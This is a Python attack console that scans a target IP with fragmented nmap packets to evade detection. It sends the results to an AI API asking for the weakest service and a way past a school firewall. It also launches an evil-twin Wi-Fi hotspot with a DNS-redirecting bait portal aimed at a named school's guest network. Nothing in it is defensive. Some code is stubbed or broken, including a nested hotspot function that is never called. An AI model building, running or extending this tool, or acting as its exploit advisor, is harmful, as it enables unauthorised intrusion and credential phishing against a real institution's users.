import subprocess
import os
import requests
import json
import time

# --- CONFIGURATION ---
API_KEY = "YOUR_API_KEY_HERE"
MODEL = "gemini-2.0-flash" 
URL = f"https://generativelanguage.googleapis.com/v1beta/models/{MODEL}:generateContent?key={API_KEY}"

# Global State
TARGET_IP = input("Enter target IP: ")
LAST_SCAN_DATA = ""

def get_ai_intel(scan_results):
    """The 'Brain': Sends Nmap data to AI for exploit strategies."""
    if not scan_results:
        return "No scan data found. Run [1] first."
    
    prompt = f"Analyze these Nmap results for {TARGET_IP}. Identify the most vulnerable service and provide a one-sentence bypass strategy for a school firewall: \n{scan_results}"
    
    payload = {"contents": [{"parts": [{"text": prompt}]}]}
    
    try:
        response = requests.post(URL, json=payload, timeout=15)
        return response.json()['candidates'][0]['content']['parts'][0]['text']
    except Exception as e:
        return f"AI Connection Error: {e}"

def start_evil_twin():
    """Initializes the Evil Twin Quarantine Environment."""
    print("\n" + "="*40)
    print("[*] DEPLOYING EVIL TWIN: 'Colegio_Menor_Secure_Guest'")
    print("[*] MODE: Mandatory Quarantine / Portal Redirect")
    print("="*40)
    
    # 1. Logic for IP Forwarding (Ensures you can bridge if needed later)
    # os.system("echo 1 > /proc/sys/net/ipv4/ip_forward") 
    
    # 2. Launching the Flask Web Portal (the bait page) as a background process
    # We use Popen so the CLI doesn't freeze
    print("[*] Launching FOG Captive Portal on Port 80...")
    portal_proc = subprocess.Popen(["python3", "portal.py"]) 
    
    print("[+] EVIL TWIN ACTIVE. Waiting for target to connect...")
    print("[!] Redirecting all DNS requests to internal FOG Landing Page.")
    return portal_proc

def main():
    global LAST_SCAN_DATA
    portal_process = None

    while True:
        os.system('clear')
        print(f"--- CIPHER ARCHITECT v3.1 [BETA] ---")
        print(f"TARGET: {TARGET_IP} | NSA PREP MODE ACTIVE")
        print("-------------------------------------")
        print("[1] STRIKE: Fragmented Nmap Scan")
        print("[2] INTEL: AI Exploit Analysis")
        print("[3] DEPLOY: FOG Stealth Lite (C++)")
        print("[4] MIRROR: Evil Twin / Quarantine Portal")
        print("[0] EXIT")
        
        choice = input("\n[CA-BETA]> ")

        if choice == "1":
            print(f"[*] Firing fragmented packets at {TARGET_IP}...")
            res = subprocess.run(["nmap", "-f", "-sV", TARGET_IP], capture_output=True, text=True)
            LAST_SCAN_DATA = res.stdout
            print(LAST_SCAN_DATA)
            input("\nScan Cached. Press Enter...")

        elif choice == "2":
            print("[*] Uploading scan to AI Engine...")
            analysis = get_ai_intel(LAST_SCAN_DATA)
            print("\n" + "="*30)
            print("AI STRATEGIC ADVISORY")
            print("="*30)
            print(analysis)
            input("\nPress Enter...")

        elif choice == "3":
            print("[*] Launching FOG Stealth Lite C++ Core...")
            subprocess.run(["./fog_stealth_lite", TARGET_IP])
            input("\nPress Enter...")

        elif choice == "4":
            print(f"[*] Launching Portal for Target: {TARGET_IP}")
            # We pass TARGET_IP as an argument to the portal script
            portal_process = subprocess.Popen(["python3", "portal.py", TARGET_IP])
            input("\nPortal is LIVE. Press Enter to return to menu...")
            def enable_hotspot(ssid, password):
                print(f"[*] Setting up Evil Twin Hotspot: {ssid}")
                os.system(f"nmcli dev wifi hotspot ifname wlan0 ssid {ssid} password {password}")
                print("[+] Hotspot Active. Awaiting connections...")

        elif choice == "0":
            if portal_process:
                portal_process.terminate() # Kill the portal on exit
            break

if __name__ == "__main__":
    main()